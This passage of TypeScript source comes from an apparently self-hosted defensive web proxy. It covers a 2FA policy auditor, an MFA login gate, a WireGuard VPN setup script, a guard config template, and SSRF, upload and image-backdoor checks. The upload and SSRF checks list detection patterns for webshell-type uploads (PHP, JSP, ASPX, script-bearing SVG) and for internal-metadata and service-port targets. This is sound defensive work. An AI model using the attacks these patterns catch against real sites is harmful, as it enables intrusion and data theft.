    findings.push({ severity: "high",
      reason: "email-only 2FA (a taken-over inbox defeats it)",
      fix: "Keep email codes alongside authenticator/passkey 2FA, never the only factor for admins" });
  }
  if (/email/.test(text) &&
      !/(?:expir\w*|one[- ]time|single[- ]use)[^.]{0,60}(?:email|code)|(?:email|code)[^.]{0,60}(?:expir\w*|one[- ]time|single[- ]use)/.test(text)) {
    findings.push({ severity: "medium",
      reason: "email security codes without stated expiry/one-time use",
      fix: "Email codes expire in minutes, work once, and resending/guessing are capped" });
  }
  if (/sms|text message/.test(text) && !/totp|authenticator|passkey|webauthn|security key/.test(text)) {
    findings.push({ severity: "high",
      reason: "SMS-only 2FA (SIM-swap / interception risk)",
      fix: "Offer authenticator app (TOTP) and passkeys; SMS only as last resort" });
  }
  check(/totp|authenticator|passkey|webauthn|security key/, "high",
    "no authenticator/passkey 2FA mentioned",
    "Enable TOTP and passkeys/WebAuthn for every user, mandatory for admins");
  check(/recovery code|backup code/, "high",
    "no recovery/backup codes (lost phone = locked out or weak reset)",
    "Issue one-time recovery codes, store only hashes, show once");
  check(/step[- ]?up|fresh|re-?auth|recent.*(?:2fa|mfa|auth)/, "medium",
    "no step-up re-authentication for sensitive changes",
    "Require fresh 2FA (minutes, not hours) for password/email/payout/API-key changes");
  check(/rate limit|lockout|attempt/, "medium",
    "no 2FA attempt rate limiting mentioned",
    "Cap code guesses per account + IP; alert on bursts");
  check(/admin.*(?:2fa|mfa|passkey)|mandatory|required for/, "medium",
    "2FA not stated mandatory for admins",
    "Make 2FA mandatory for admin/staff accounts, no exceptions");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "high" ? 25 : 12), 0));
  return { ok: !findings.some((f) => f.severity === "high"), score, findings };
}
export class TwoFactorGuard {
  private options: TwoFactorOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0 };
  constructor(options: TwoFactorOptions = {},
    alert: Alert = (m) => console.warn("[2fa]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  configured() { return (this.options.userPaths ?? []).length > 0; }
  decide(input: { ip?: string; path?: string;
      headers?: Record<string, any> }):
    { allow: boolean; status?: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    const userPaths = this.options.userPaths ?? [];
    if (!userPaths.some((prefix) => path.startsWith(normalizePath(prefix)))) {
      this.counts.allowed++;
      return { allow: true, reasons: [] };
    }
    const key = process.env[this.options.assertionKeyEnv ?? "TWO_FACTOR_KEY"] ?? "";
    const ok = verifyTwoFactorAssertion(key, {
      userHash: String(input.headers?.["x-xgo-2fa-user"] ?? ""),
      method: String(input.headers?.["x-xgo-2fa-method"] ?? ""),
      ts: Number(input.headers?.["x-xgo-2fa-ts"] ?? 0),
      sig: String(input.headers?.["x-xgo-2fa-sig"] ?? ""),
      freshMinutes: this.options.freshMinutes,
      methods: this.options.methods ??
        (this.options.emailCodes?.allowUserMethod
          ? ["totp", "webauthn", "recovery", "email"]
          : ["totp", "webauthn", "recovery"]) });
    if (ok) { this.counts.allowed++; return { allow: true, reasons: [] }; }
    this.counts.denied++;
    this.alert(`2FA GUARD blocked ${path} from ${input.ip ?? "?"} — ` +
      "no fresh signed 2FA assertion issued by the app");
    return { allow: this.options.mode === "monitor", status: 403,
      reasons: ["fresh user 2FA required"] };
  }
}

function isAdminPath(url: string, paths: string[]): boolean {
  let path: string;
  try {
    path = new URL("http://x/" + decodeURIComponent(url.split("?")[0]).replace(/\\/g, "/").replace(/^\/+/, "")).pathname;
  } catch { return true; } // unreadable path: treat as protected
  path = path.replace(/;[^/]*/g, "").replace(/\/{2,}/g, "/").toLowerCase();
  return paths.some((p) => path === p || path.startsWith(p + "/") || path.startsWith(p + "."));
}

function mfaForm(message: string, emailEnabled: boolean): string {
  const emailButton = emailEnabled
    ? `<form method="post"><button name="action" value="email">Email me a security code</button></form>`
    : "";
  return `<meta name="viewport" content="width=device-width">` +
    `<form method="post"><p>${message}</p>` +
    `<input name="code" inputmode="text" autocomplete="one-time-code" maxlength="20" required>` +
    `<button>Verify</button></form>${emailButton}`;
}

function mfaGate(paths: string[], secure: boolean, shield: Shield, requireSecret = false,
  bindToIp = false, twoFactor: TwoFactorOptions = {}) {
  const secret = process.env.MFA_SECRET ?? "";
  if ((paths.length || requireSecret) && secret.length < 32) throw new Error("Set MFA_SECRET (run: defence-bot.ts --mfa-setup)");
  const signingKey = randomBytes(32); // sessions end when the bot restarts
  const sessionMs = (twoFactor.sessionMinutes ?? 60) * 60_000;
  const freshMs = (twoFactor.freshMinutes ?? 10) * 60_000;
  const recovery = new RecoveryCodeStore(
    (process.env.MFA_RECOVERY_HASHES ?? "").split(","));
  const emailOpts = twoFactor.emailCodes ?? {};
  const emailEnabled = emailOpts.enabled === true;
  const emailStore = emailEnabled
    ? new EmailCodeStore(process.env.EMAIL_CODE_KEY || secret, emailOpts) : undefined;
  const emailSendsByIp = new Map<string, number[]>();
  let emailGlobalSends: number[] = [];
  const token = (expires: number, issued: number, ip = "") =>
    expires + "." + issued + "." +
    createHmac("sha256", signingKey)
      .update(expires + "|" + issued + "|" + (bindToIp ? ip : "")).digest("hex");
  let usedStep = 0, globalTries = 0, windowStart = 0;
  const triesByIp = new Map<string, number>();

  // Returns true if it has answered the request itself.
  return async (req: any, res: any, force = false): Promise<boolean> => {
    if (!force && !isAdminPath(req.url, paths)) return false;

    const now = Date.now();
    const cookie = /(?:^|;\s*)mfa=(\d+)\.(\d+)\.([0-9a-f]+)/.exec(req.headers.cookie ?? "");
    if (cookie && Number(cookie[1]) > now) {
      const expected = token(Number(cookie[1]), Number(cookie[2]),
        String(req.ip || "")).split(".")[2];
      const valid = cookie[3].length === expected.length &&
        timingSafeEqual(Buffer.from(cookie[3]), Buffer.from(expected));
      // Step-up: sensitive/persistence changes need a *fresh* 2FA pass,
      // not just any unexpired session cookie.
      if (valid && (!force || now - Number(cookie[2]) <= freshMs)) return false;
    }

    let message = force
      ? "Fresh 2FA required for this change. Enter the code from your authenticator app (or a one-time recovery code)."
      : "Enter the code from your authenticator app (or a one-time recovery code).";
    if (emailEnabled) message += " Or email yourself a security code below.";
    let emailCookie = "";
    if (req.method === "POST") {
      let body = "";
      try {
        for await (const c of req) {
          body += c;
          if (body.length > 1000) { res.statusCode = 413; res.end(); return true; }
        }
      } catch { res.end(); return true; }
      const form = new URLSearchParams(body);
      const code = form.get("code") ?? "";
      if (form.get("action") === "email") {
        const ipKey2 = String(req.ip || "unknown");
        if (!emailEnabled || !emailStore) {
          message = "Email security codes are not switched on for this bot.";
        } else if (String(req.headers["sec-fetch-site"] ?? "") === "cross-site") {
          message = "Email code request refused (cross-site). Open this page directly.";
        } else {
          const cooldownMs = Math.min(Math.max(emailOpts.resendCooldownSeconds ?? 60, 0), 600) * 1000;
          const maxPerHour = Math.min(Math.max(emailOpts.maxSendsPerHour ?? 5, 1), 20);
          const recent = (emailSendsByIp.get(ipKey2) ?? []).filter((t) => now - t < 3_600_000);
          emailGlobalSends = emailGlobalSends.filter((t) => now - t < 3_600_000);
          if (recent.length && now - recent[recent.length - 1] < cooldownMs) {
            message = "A code was just sent. Wait a minute before asking again, " +
              "and check spam/junk.";
          } else if (recent.length >= maxPerHour || emailGlobalSends.length >= 20) {
            message = "Too many email codes requested. Use your authenticator " +
              "app or a recovery code, or try again later.";
          } else {
            const issued = emailStore.issue("owner", "owner-admin", now);
            try {
              const sent = await sendEmailSecurityCode({
                to: process.env[emailOpts.ownerEmailEnv ?? "EMAIL_2FA_TO"] ?? "",
                code: issued.code, purpose: "owner-admin",
                expiresMinutes: emailOpts.expiryMinutes ?? 10,
                webhookUrl: process.env[emailOpts.webhookUrlEnv ?? "EMAIL_2FA_WEBHOOK_URL"],
                webhookKey: process.env[emailOpts.webhookKeyEnv ?? "EMAIL_2FA_WEBHOOK_KEY"] });
              recent.push(now); emailSendsByIp.set(ipKey2, recent);
              emailGlobalSends.push(now);
              emailCookie = `email2fa=${issued.challengeId}; Path=/; HttpOnly; SameSite=Strict; Max-Age=${Math.floor((issued.expiresAt - now) / 1000)}${secure ? "; Secure" : ""}`;
              message = `Security code sent to ${sent.masked}. It expires in ` +
                `${emailOpts.expiryMinutes ?? 10} minutes and works once.`;
            } catch {
              emailStore.cancel(issued.challengeId);
              message = "Could not send the email code. Use your authenticator " +
                "app or a recovery code, and check the mail webhook setup.";
            }
          }
        }
        res.writeHead(401, { "Content-Type": "text/html; charset=utf-8",
          "Cache-Control": "no-store", "X-Frame-Options": "DENY",
          "X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer",
          "Content-Security-Policy": "default-src 'none'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'",
          ...(emailCookie ? { "Set-Cookie": emailCookie } : {}) });
        res.end(mfaForm(message, emailEnabled));
        return true;
      }
      if (now - windowStart > 300_000) { windowStart = now; globalTries = 0; triesByIp.clear(); }
      const ipKey = String(req.ip || "unknown");
      const ipTries = (triesByIp.get(ipKey) ?? 0) + 1;
      triesByIp.set(ipKey, ipTries);
      const step = Math.floor(now / 30_000);
      // Per-IP cap stops one source guessing; the higher global cap stops a
      // distributed guess without letting one attacker lock the owner out.
      const withinCaps = ipTries <= 10 && ++globalTries <= 50;
      const match = withinCaps
        ? [step - 1, step, step + 1].find((t) => t > usedStep && code.length === 6 &&
            timingSafeEqual(Buffer.from(totp(secret, t)), Buffer.from(code)))
        : undefined;
      const recoveryOk = match === undefined && withinCaps && recovery.verify(code);
      const emailChallenge = /(?:^|;\s*)email2fa=([0-9a-f]{32})/.exec(req.headers.cookie ?? "")?.[1] ?? "";
      const emailOk = match === undefined && !recoveryOk && withinCaps &&
        Boolean(emailStore) && emailChallenge.length === 32 &&
        emailStore!.verify(emailChallenge, "owner", "owner-admin", code, now);
      if (match !== undefined || recoveryOk || emailOk) {
        if (match !== undefined) usedStep = match;
        triesByIp.delete(String(req.ip || "unknown")); // each code works once
        res.writeHead(303, {
          "Set-Cookie": `mfa=${token(now + sessionMs, now, String(req.ip || ""))}; Path=/; HttpOnly; SameSite=Strict; Max-Age=${Math.floor(sessionMs / 1000)}${secure ? "; Secure" : ""}`,
          Location: "/" + String(req.url).replace(/^\/+/, ""),
        });
        res.end();
        return true;
      }
      shield.loginFailed(req.ip, "mfa");
      message = "Wrong or used code. Wait for the next one.";
    }
    res.writeHead(401, { "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store", "X-Frame-Options": "DENY",
      "X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer",
      "Content-Security-Policy": "default-src 'none'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'" });
    res.end(mfaForm(message, emailEnabled));
    return true;
  };
}

// ===== built-in setup files =====
const VPN_SCRIPT = "#!/usr/bin/env bash\n# Xgo hardened WireGuard VPN: admin-only split tunnel. Ubuntu/Debian.\n# Usage: sudo bash vpn-setup.sh your.server.address\n# Military-grade STYLE (zero-trust/fail-closed), not a certification.\nset -euo pipefail\n[ $# -eq 1 ] || { echo \"Usage: sudo bash vpn-setup.sh your.server.address\"; exit 1; }\n[ \"$(id -u)\" -eq 0 ] || { echo \"Run with sudo\"; exit 1; }\n[ ! -e /etc/wireguard/wg0.conf ] || { echo \"wg0.conf already exists; not overwriting\"; exit 1; }\ncase \"$1\" in *[!A-Za-z0-9.-]*|\"\") echo \"Endpoint must be a plain hostname or IP\"; exit 1;; esac\napt-get update && apt-get install -y wireguard qrencode iptables\numask 077\nserver_key=$(wg genkey); client_key=$(wg genkey); shared=$(wg genpsk)\n# No IP forwarding/NAT: VPN peers can reach ONLY this server, nothing else.\ncat > /etc/wireguard/wg0.conf <<CONF\n[Interface]\nAddress = 10.8.0.1/24\nListenPort = 51820\nPrivateKey = $server_key\nSaveConfig = false\nPostUp = iptables -I INPUT -i wg0 -d 10.8.0.1 -p tcp --dport 443 -j ACCEPT; iptables -I INPUT -i wg0 -j DROP; iptables -I FORWARD -i wg0 -j DROP\nPostDown = iptables -D INPUT -i wg0 -d 10.8.0.1 -p tcp --dport 443 -j ACCEPT; iptables -D INPUT -i wg0 -j DROP; iptables -D FORWARD -i wg0 -j DROP\n\n[Peer]\n# staff1 \u2014 rename, set an expiry in config.json vpn.peers, revoke by deleting this block + wg syncconf\nPublicKey = $(echo \"$client_key\" | wg pubkey)\nPresharedKey = $shared\nAllowedIPs = 10.8.0.2/32\nCONF\ncat > staff1.conf <<CONF\n[Interface]\nAddress = 10.8.0.2/32\nPrivateKey = $client_key\nMTU = 1280\n\n[Peer]\nPublicKey = $(echo \"$server_key\" | wg pubkey)\nPresharedKey = $shared\nEndpoint = $1:51820\nAllowedIPs = 10.8.0.1/32\nPersistentKeepalive = 25\nCONF\nchmod 600 /etc/wireguard/wg0.conf staff1.conf\nsysctl -w net.ipv4.ip_forward=0 >/dev/null\nsystemctl enable --now wg-quick@wg0\ncommand -v ufw >/dev/null && ufw allow 51820/udp\nqrencode -t ansiutf8 < staff1.conf\necho \"Done. staff1.conf is SECRET: move it to the device, then delete it here.\"\necho \"Admin paths: set vpn.networks=[\\\"10.8.0.0/24\\\"] + named vpn.peers in config.json.\"\necho \"Rotate keys yearly; revoke a lost device immediately (delete its [Peer] block).\"\n";
const CONFIG_TEMPLATE = "{\n  \"port\": 443,\n  \"target\": \"http://127.0.0.1:3000\",\n  \"key\": \"key.pem\",\n  \"cert\": \"cert.pem\",\n  \"trustedIps\": [],\n  \"trustedNetworks\": [],\n  \"blockedNetworks\": [],\n  \"watchFiles\": [],\n  \"watchDirectories\": [],\n  \"mfaPaths\": [\"/admin\", \"/api/admin\"],\n  \"allowedHosts\": [],\n  \"trustedOrigins\": [],\n  \"crossSiteGuard\": true,\n  \"cookieHardening\": true,\n  \"minPasswordLength\": 12,\n  \"leakedPasswordFailClosed\": false,\n  \"bindMfaToIp\": false,\n  \"persistenceMfa\": true,\n  \"agentGuard\": { \"mode\": \"enforce\", \"slowScore\": 50, \"blockScore\": 80, \"slowMinutes\": 5 },\n  \"credentialGuard\": { \"mode\": \"enforce\" },\n  \"imageGuard\": { \"mode\": \"enforce\", \"strictMetadata\": false, \"maxInspectBytes\": 10485760 },\n  \"vpn\": { \"mode\": \"enforce\", \"networks\": [\"10.8.0.0/24\"], \"peers\": [], \"requireForPersistence\": true },\n  \"dropbox\": { \"mode\": \"enforce\", \"webhookPaths\": [\"/dropbox/webhook\"] },\n  \"aiDefence\": { \"mode\": \"enforce\", \"maxRequestsPerMinute\": 30 },\n  \"killSwitch\": { \"autoEngageOnSwarm\": true },\n  \"legacyGuard\": { \"mode\": \"enforce\" },\n  \"ddosGuard\": { \"mode\": \"enforce\" },\n  \"sentinel\": { \"mode\": \"enforce\", \"inspectAllWrites\": true, \"maxResponseInspectBytes\": 1048576, \"allowResponsePaths\": [] },\n  \"cloneGuard\": { \"mode\": \"enforce\" },\n  \"secretShellGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [] },\n  \"adPathGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"tier0Names\": [] },\n  \"exploitGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [] },\n  \"twoFactor\": { \"mode\": \"enforce\", \"userPaths\": [], \"freshMinutes\": 10, \"sessionMinutes\": 60, \"emailCodes\": { \"enabled\": false, \"expiryMinutes\": 10, \"maxAttempts\": 5, \"resendCooldownSeconds\": 60, \"maxSendsPerHour\": 5, \"allowUserMethod\": false } },\n  \"sqlGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [] },\n  \"osintPrivacyGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctNumbersPerHour\": 20, \"maxPhonesPerResponse\": 10 },\n  \"subdomainGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctHostsPerHour\": 30, \"maxSubdomainsPerResponse\": 20 },\n  \"censysGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctTargetsPerHour\": 50, \"maxServicesPerResponse\": 20 },\n  \"malwareGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxSamplesPerResponse\": 20 },\n  \"staticGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxSamplesPerResponse\": 20 },\n  \"scamGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"protectedBrands\": [] },\n  \"videoToolsGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxCapturesPerResponse\": 20 },\n  \"whatsappGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctNumbersPerHour\": 20, \"maxPhonesPerResponse\": 10 },\n  \"defenceToolsGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxFindingsPerResponse\": 20 },\n  \"blackTraceGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctIdentitiesPerHour\": 20, \"maxIdentitiesPerResponse\": 10 },\n  \"agentSwarmGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"windowMinutes\": 5, \"maxSourcesPerPayload\": 5, \"maxIpsPerFingerprint\": 5, \"maxSourcesPerPathPerMinute\": 8, \"maxEndpointsPerSwarm\": 10, \"maxBurstPerMinute\": 25, \"maxSourcesPerCategory\": 6 },\n  \"userAccessGuard\": { \"mode\": \"enforce\", \"protectedPaths\": [\"/account\", \"/settings\", \"/profile\", \"/billing\"], \"freshMinutes\": 10, \"allowEmailMethod\": false },\n  \"mobileCompromiseGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctDevicesPerHour\": 20, \"maxIndicatorsPerResponse\": 20, \"requirePhoneBiometricPasskey\": false, \"protectedPaths\": [\"/account\", \"/settings\", \"/profile\", \"/billing\"], \"freshMinutes\": 10 },\n  \"deepHlrGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctNumbersPerHour\": 20, \"maxNumbersPerResponse\": 10 },\n  \"anonEyeGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctIpsPerHour\": 50, \"maxIpsPerResponse\": 20 },\n  \"flipperGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctBssidsPerHour\": 50, \"maxNetworksPerResponse\": 20 },\n  \"firewallSettingsGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"freshMinutes\": 10 },\n  \"artexGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctTargetsPerHour\": 50, \"maxFindingsPerResponse\": 20 },\n  \"militaryGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"criticalPaths\": [], \"compartments\": [], \"freshMinutes\": 10, \"breakGlassMinutes\": 15, \"maxClassifiedPerResponse\": 20 },\n  \"eagleOsintGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctSeedsPerHour\": 20, \"maxIdentitiesPerResponse\": 10 },\n  \"antiMalwareGuard\": { \"mode\": \"enforce\", \"blockScore\": 55, \"allowPaths\": [], \"allowResponsePaths\": [], \"maxDistinctExecutablesPerHour\": 20, \"maxPayloadsPerResponse\": 20 }\n}\n";

// Upgrade: blocked IPs are saved to disk, so a restart no longer frees attackers.
function keepBlocks(shield: any, file: string) {
  const maps: Record<string, Map<string, number>> = { banned: shield.banned, trapped: shield.trapped, strikes: shield.strikes,
    agentBlocked: shield.agent.blocked };
  try {
    const saved = JSON.parse(readFileSync(file, "utf8"));
    const now = Date.now();
    for (const [name, map] of Object.entries(maps)) {
      for (const [k, v] of saved[name] ?? []) {
        if (name === "strikes" || Number(v) > now) map.set(k, Number(v));
      }
    }
  } catch (e: any) {
    if (e.code !== "ENOENT") console.warn("Could not load saved blocks:", e.message);
  }
  const save = () => {
    try {
      const now = Date.now();
      const pruned = Object.fromEntries(Object.entries(maps).map(([n, m]) =>
        [n, [...m].filter(([, v]) => n === "strikes" || v > now)]));
      writeFileSync(file + ".tmp", JSON.stringify(pruned), { mode: 0o600 });
      renameSync(file + ".tmp", file);
    } catch (e: any) { console.warn("Could not save blocks:", e.message); }
  };
  setInterval(save, 10_000).unref();
  return save;
}


// ===== highest-spec helpers + MULTI-LAYER FIREWALL (6 layers) =====
// Six independent layers, all must pass (defence in depth):
//  Layer 3 "identity firewall" — credentials in URLs, unsigned JWTs,
//    Basic-auth-over-HTTP, duplicate session cookies.
//  Layer 4 "response firewall" — CORS wildcard+credentials, open redirects
//    off sensitive pages, banner leaks, cacheable secrets (egress side).
//  Layer 5 "behaviour firewall" — Agent Guard scoring + Credential Guard
//    velocity + swarm lockdown (below, in Shield/Command).
//  Layer 6 "integrity/audit" — signed hash-chained log, file/folder
//    integrity watch, persistence MFA, RED lockdown (Command layer).
//  Layer 1 "edge firewall"  — network/protocol: blocked CIDRs, method
//    allowlist, Host allowlist, framing/smuggling checks, header/URL/query
//    size caps, control characters, per-IP + global concurrency caps.
//  Layer 2 "app firewall"   — application/WAF: payload inspection, JSON
//    structure abuse, SSRF-URL checks, upload magic-byte/extension checks,
//    honeytokens. A bypass in one layer still faces the other, and each
//    layer scores/logs separately so you can see which one caught it.
export function isPrivateOrReservedIp(ip: string): boolean {
  const clean = String(ip || "").trim().toLowerCase().replace(/^\[|\]$/g, "").replace(/^::ffff:/, "");
  if (["localhost", "::1", "::", "0.0.0.0"].includes(clean)) return true;
  const cidrs = ["0.0.0.0/8", "10.0.0.0/8", "100.64.0.0/10", "127.0.0.0/8",
    "169.254.0.0/16", "172.16.0.0/12", "192.0.0.0/24", "192.0.2.0/24",
    "192.88.99.0/24", "192.168.0.0/16", "198.51.100.0/24", "198.18.0.0/15",
    "203.0.113.0/24", "224.0.0.0/4", "240.0.0.0/4",
    "::1/128", "64:ff9b::/96", "100::/64", "2001:db8::/32", "fc00::/7", "fe80::/10", "ff00::/8"];
  return cidrs.some((c) => ipInCidr(clean, c));
}

// Check a user-supplied URL (webhook/callback/import) before your app fetches
// it. Note: DNS rebinding still needs resolution-time checks in the app;
// this catches literal/encoded internal targets at the proxy.
export function ssrfUrlIssues(raw: string): string[] {
  const issues: string[] = [];
  let url: URL;
  try { url = new URL(String(raw || "")); } catch { return ["unreadable URL"]; }
  if (!["http:", "https:"].includes(url.protocol)) issues.push("non-http(s) URL scheme");
  if (url.username || url.password) issues.push("credentials embedded in URL");
  const host = url.hostname.toLowerCase().replace(/^\[|\]$/g, "");
  if (host === "localhost" || host.endsWith(".localhost") || host.endsWith(".local") ||
      host.endsWith(".internal") || host === "metadata.google.internal") {
    issues.push("internal hostname in URL");
  }
  if (/^\d+$/.test(host) || /^0x[0-9a-f]+$/i.test(host) ||
      /^(?:0\d+\.){3}0\d+$/.test(host)) issues.push("encoded IP address in URL");
  else if (isPrivateOrReservedIp(host)) issues.push("private/reserved IP in URL");
  if (url.port && ["22", "25", "2375", "2376", "3306", "5432", "6379", "9200", "11211", "27017"].includes(url.port)) {
    issues.push("internal service port in URL");
  }
  return issues;
}

// Structural JSON abuse: duplicate keys (parser differentials), huge key /
// array counts. Depth is checked in inspectPayload.
export function jsonStructureIssues(text: string): string[] {
  const body = String(text || "").trim();
  if (!body.startsWith("{") && !body.startsWith("[")) return [];
  const issues: string[] = [];
  const keys = body.match(/"[^"\\]{1,128}"\s*:/g) ?? [];
  if (keys.length > 1000) issues.push("excessive JSON key count");
  // Duplicate keys at the same object level: scan with a simple stack.
  const stack: Set<string>[] = [];
  let inString = false, escaped = false, current = "", duplicate = false;
  for (let i = 0; i < body.length && !duplicate; i++) {
    const ch = body[i];
    if (inString) {
      if (escaped) escaped = false;
      else if (ch === "\\") escaped = true;
      else if (ch === '"') {
        inString = false;
        let j = i + 1;
        while (j < body.length && /\s/.test(body[j])) j++;
        if (body[j] === ":" && stack.length) {
          if (stack[stack.length - 1].has(current)) duplicate = true;
          stack[stack.length - 1].add(current);
        }
        current = "";
      } else current += ch;
    } else if (ch === '"') { inString = true; current = ""; }
    else if (ch === "{") stack.push(new Set());
    else if (ch === "}") stack.pop();
  }
  if (duplicate) issues.push("duplicate JSON keys");
  return issues;
}

const UPLOAD_MAGIC: Record<string, number[][]> = {
  png: [[0x89, 0x50, 0x4e, 0x47]], jpg: [[0xff, 0xd8, 0xff]], jpeg: [[0xff, 0xd8, 0xff]],
  gif: [[0x47, 0x49, 0x46, 0x38]], pdf: [[0x25, 0x50, 0x44, 0x46]],
  zip: [[0x50, 0x4b, 0x03, 0x04], [0x50, 0x4b, 0x05, 0x06]],
  webp: [[0x52, 0x49, 0x46, 0x46]],
};
export function uploadIssues(filename: string, contentType = "",
  bytes?: Uint8Array, text = ""): string[] {
  const issues: string[] = [];
  const name = String(filename || "").toLowerCase().split(/[\\/]/).pop() ?? "";
  const parts = name.split(".").filter(Boolean);
  const ext = parts.length > 1 ? parts[parts.length - 1] : "";
  const dangerous = ["php", "php3", "php4", "php5", "phtml", "jsp", "jspx", "asp", "aspx",
    "ashx", "cfm", "sh", "bash", "exe", "dll", "com", "scr", "jar", "war", "ps1", "bat",
    "cmd", "vbs", "js", "mjs", "html", "htm", "xhtml", "hta", "svgz"];
  if (dangerous.includes(ext)) issues.push("dangerous upload extension ." + ext);
  if (parts.length > 2 && parts.slice(1, -1).some((part) => dangerous.includes(part))) {
    issues.push("double-extension upload disguise");
  }
  if (name.includes("\0") || /[\r\n]/.test(String(filename))) issues.push("control character in filename");
  if (ext === "svg" && /<script|on\w+\s*=|javascript:/i.test(text)) {
    issues.push("script-bearing SVG upload");
  }
  if (bytes && UPLOAD_MAGIC[ext]) {
    const okMagic = UPLOAD_MAGIC[ext].some((magic) =>
      magic.every((byte, i) => bytes[i] === byte));
    if (!okMagic) issues.push("upload content does not match ." + ext + " extension");
  }
  if (bytes && bytes.length > 4) {
    const head = Buffer.from(bytes.slice(0, 512)).toString("latin1").toLowerCase();
    if (head.includes("<?php") || head.includes("<script") || head.startsWith("mz")) {
      if (!["txt", "md"].includes(ext)) issues.push("executable/script content in upload");
    }
  }
  void contentType;
  return issues;
}

// ===== BACKDOOR IMAGE FIREWALL — six layers (B1–B6), military-grade STYLE =====
// A "mirrored image" backdoor hides code inside a file that looks like a
// picture: a polyglot (valid image + valid script/archive), payload appended
// after the image end marker, script in EXIF/comment/text chunks, an SVG
// carrying script, or the same planted image mirrored in from many sources.
// Six independent layers, all must pass; each scores/logs separately:
//  B1 Perimeter identity — filename/extension/MIME/magic-byte agreement,
//     double-extension and control/unicode disguises, format allowlist.
//  B2 Structural integrity — full PNG/JPEG/GIF/WebP/BMP/SVG structure walk:
//     chunk/marker lengths, PNG CRCs, exact end-of-image at EOF (no trailing
//     payload), truncation, dimension/pixel-bomb caps.
//  B3 Payload/polyglot — embedded archive/executable/script signatures in
//     metadata, comment and trailing regions; second-format headers.
//  B4 Mirror/behaviour — identical image hash mirrored from many IPs,
//     repeat rejected uploads from one source (escalating refusal).
//  B5 Privilege/persistence — image uploads aimed at plugin/theme/template/
//     backup/restore/import/admin destinations or config filenames.
//  B6 Audit/quarantine — fail-closed on unparseable/oversize images, hash-only
//     accounting into the signed log, monitor mode to watch before enforcing.
// Military-grade STYLE means zero-trust, fail-closed, least-privilege
// engineering. Honest limit: it is NOT a military certification, accreditation
// or government approval, and no proxy can prove an image carries no
// steganographic payload in its pixels — re-encode/strip metadata in the app
// for the strongest guarantee (strictMetadata rejects metadata carriers).
export type ImageGuardOptions = {
  mode?: "enforce" | "monitor";
  strictMetadata?: boolean;       // reject EXIF/XMP/comment/text chunks outright
  allowedFormats?: string[];      // default png/jpeg/gif/webp/bmp/svg
  maxPixels?: number;             // default 40 megapixels (pixel-bomb cap)
  maxDimension?: number;          // default 16384
  maxInspectBytes?: number;       // default 10 MiB; larger images fail closed
  mirrorIpThreshold?: number;     // distinct IPs mirroring one hash (default 5)
  mirrorWindowMs?: number;        // default 1 hour
  repeatRejectLimit?: number;     // rejected uploads per IP before refusal (3)
};
export type ImageInspection = {
  allow: boolean; score: number; reasons: string[]; layers: string[];
  format?: string; width?: number; height?: number; sha256: string;
};
type ImageParse = { format?: string; width?: number; height?: number;
  reasons: string[]; metadata: string[]; metadataText: string };

const IMAGE_MIME: Record<string, string> = {
  png: "image/png", jpg: "image/jpeg", jpeg: "image/jpeg", gif: "image/gif",
  webp: "image/webp", bmp: "image/bmp", svg: "image/svg+xml",
  avif: "image/avif", heic: "image/heic", heif: "image/heif",
  tif: "image/tiff", tiff: "image/tiff", ico: "image/x-icon",
};
